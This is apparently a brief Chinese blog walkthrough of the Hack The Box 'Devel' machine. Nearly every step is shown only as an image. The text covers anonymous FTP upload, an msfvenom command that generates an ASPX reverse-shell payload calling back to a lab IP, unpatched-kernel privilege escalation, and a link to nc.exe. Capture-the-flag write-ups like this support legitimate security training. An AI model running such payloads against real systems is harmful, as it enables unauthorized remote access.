---
title: "HTB · Devel"
published: 2024-10-11T14:43:00.000+00:00
description: "ftp匿名登录: HTTP配合： 生成木马： msfvenom -p windows/shell reverse tcp LHOST=10.10.16.15 LPORT=8889 -f aspx -o cxk.aspx 没有任何补丁： 内核"
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

ftp匿名登录:

![](./img-04.webp)

HTTP配合：

![](./img-05.webp)

生成木马：

msfvenom -p windows/shell_reverse_tcp LHOST=10.10.16.15 LPORT=8889 -f aspx -o cxk.aspx

![](./img-06.webp)

![](./img-07.webp)

![](./img-08.webp)

## 提权

没有任何补丁：

![](./img-09.webp)

内核提权试试：

![](./img-10.webp)

![](./img-11.webp)

上传32位的nc:

[https://github.com/int0x33/nc.exe/blob/master/nc.exe](https://github.com/int0x33/nc.exe/blob/master/nc.exe)

![](./img-12.webp)

![](./img-13.webp)

6988a0c5429f9c38b48a927333d8701a

![](./img-14.webp)